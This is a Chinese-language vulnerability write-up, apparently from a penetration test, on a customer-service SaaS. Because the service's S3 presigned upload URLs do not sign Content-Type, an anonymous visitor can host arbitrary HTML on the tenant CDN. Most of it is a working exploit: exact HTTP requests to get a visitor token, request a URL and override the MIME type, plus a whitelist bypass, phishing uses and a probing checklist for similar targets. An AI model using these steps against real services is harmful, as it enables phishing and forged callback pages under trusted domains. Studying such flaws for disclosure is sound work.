# helpdeskin 客服 SaaS：访客令牌签发的 S3 预签名 URL 不绑定 Content-Type → 租户 CDN 上托管任意 HTML

## 结论
`POST /api/upload/sign.php` 返回的 S3 presigned PUT URL 中 `X-Amz-SignedHeaders=host`，
签名不覆盖 `Content-Type`。因此：
- 申请阶段声明 `content_type=text/plain`（以及 filename 用 `.txt`）可以通过服务端扩展名白名单；
- 真正 PUT 时把请求头改成 `Content-Type: text/html` 仍然通过签名校验；
- 对象经租户 CDN 回读时是 `text/html`，浏览器原样渲染 → 在服务商（SaaS）租户前缀下托管任意网页。

前提：拿到该 SaaS 的**公开 embed key**（硬编码在公开聊天页 HTML/JS，本目标为 `michat.html` 里的 `X-Website-Key`），无需任何账号。
访客角色只能操作自己新建的 `conversation_id`。

## 复现步骤（实测）

### 0) 取公开 embed key
在公开聊天页 / 嵌入 JS 里检索 `X-Website-Key`（或 `website_key` / `embed_key`）。
key 虽为公开资源，仍按凭据对待，不要写入报告正文。

### 1) 用 embed key 换 visitor 角色 JWT（无需登录）
```http
POST https://<SAAS>/api/embed_session.php
Content-Type: application/json
X-Website-Key: <EMBED_KEY>

{"client":{"uid":"<任意唯一串>"}}
```
返回：
```json
{"ok":true,"tenant_id":274,"website_id":288,"conversation_id":<CID>,
 "visitor_id":"v_<...>","access_token":"<JWT>"}
```
JWT claims 关键字段：`role=visitor`、`tid=<tenant_id>`、`cid=<conversation_id>`。
判据：200 且 `ok:true` 并给出 `conversation_id` + `access_token`。

### 2) 申请预签名上传 URL（声明白名单内的类型）
```http
POST https://<SAAS>/api/upload/sign.php
Authorization: Bearer <VISITOR_JWT>
Content-Type: application/json

{"conversation_id":<CID>,"filename":"probe.txt","content_type":"text/plain","file_size":60}
```
返回（字段示例）：
```json
{"ok":true,"upload_id":3184655,"method":"PUT",
 "upload_url":"https://<BUCKET>.s3.ap-northeast-1.amazonaws.com/<TENANT>/2026/11/<KEY>.txt
   ?X-Amz-Algorithm=AWS4-HMAC-SHA256
   &X-Amz-Credential=<AKID>%2F20261105%2Fap-northeast-1%2Fs3%2Faws4_request
   &X-Amz-Date=20261105T005135Z
   &X-Amz-SignedHeaders=host
   &X-Amz-Expires=1200
   &X-Amz-Signature=<SIG>"}
```
★**核心判据**：`X-Amz-SignedHeaders=host` —— 签名只覆盖 host。
若为 `host;content-type`，则改 MIME 会 403，本条不成立，立即放弃。

### 3) 覆盖 Content-Type 上传 HTML
```http
PUT <UPLOAD_URL>
Content-Type: text/html

<html><body><h1>ARTEX-36251-MIME</h1></body></html>
```
→ `HTTP/1.1 200`，空响应体（S3 PUT 成功）。
失败特征：`403 SignatureDoesNotMatch` = 签名绑定了 content-type、改了签名覆盖的其他头、或 URL 已过期（默认 1200s）。

### 4) 经租户 CDN 回读
```http
GET https://<TENANT_CDN>/<TENANT>/2026/11/<KEY>.txt
```
→ `HTTP/1.1 200`、`Content-Type: text/html`、`X-Cache: Miss from cloudfront`，
正文与上传的 HTML 逐字节一致。

注意桶域名（`*.s3.<region>.amazonaws.com`）与对外回显域名（CloudFront）是两套；
回显域名从该租户其他公开资源（头像/附件 URL）中取同前缀即可确认。

## 判据汇总（三条同时成立才算数）
1. `X-Amz-SignedHeaders` 中**不含** `content-type`（只有 host）；
2. 用 `Content-Type: text/html` PUT 预签名 URL 返回 200，而非 403 SignatureDoesNotMatch；
3. 回读对象返回 `Content-Type: text/html` 且正文原样（非 attachment 下载、非 text/plain）。

## 失败时的常见原因
- 预签名已过期（`X-Amz-Expires` 默认 1200s）→ 重新申请，签完立即 PUT。
- 用别人的 `conversation_id` → visitor 角色只能操作自建会话，返回 403/404。
- 上传时加了 `x-amz-*` 其他头或改了 query → 签名覆盖范围变化，403。
- CDN 层另有 `Content-Disposition: attachment` 或强制 `text/plain` 规则 → 需单独验证；
  本目标实测无此限制。
- 把「扩展名白名单拒绝 html/svg」误判为防护有效：白名单只在申请阶段看声明值，
  不约束实际 PUT 的 MIME。用 `.txt`/`.png` 声明 + `text/html` 落地即可绕过。

## 影响面（为什么值得记）
- 任意 HTML/JS 页面托管在**服务商 SaaS 的租户 CDN 域名**下（路径含租户号），
  可做钓鱼页、伪造 OAuth/支付回调页、绕过基于域名的链接与邮件过滤。
- 页面与真实业务同域同前缀，社工可信度显著高于自建域名。
- 同一套 embed key 机制在同类客服 SaaS 里很常见：拿到 key 就等于拿到一个
  可写对象存储的"匿名上传工位"，应作为该类产品的固定探测项。

## 探路顺序（同类目标）
1. 公开聊天嵌入页/JS 搜 `X-Website-Key` / `embed_key`；
2. 试 `POST /api/embed_session.php` 拿 visitor JWT；
3. 试 `POST /api/upload/sign.php`，第一眼看 `X-Amz-SignedHeaders`；
4. 只在 `SignedHeaders=host` 时才继续做 MIME 覆盖与 CDN 回读。

## 脱敏说明
embed key、visitor JWT、`X-Amz-Credential` 的 AKID、`X-Amz-Signature` 均以占位符表示；
正文与复现步骤不含任何真实凭据原值。租户号与 CDN/桶名仅作为同产品识别特征保留。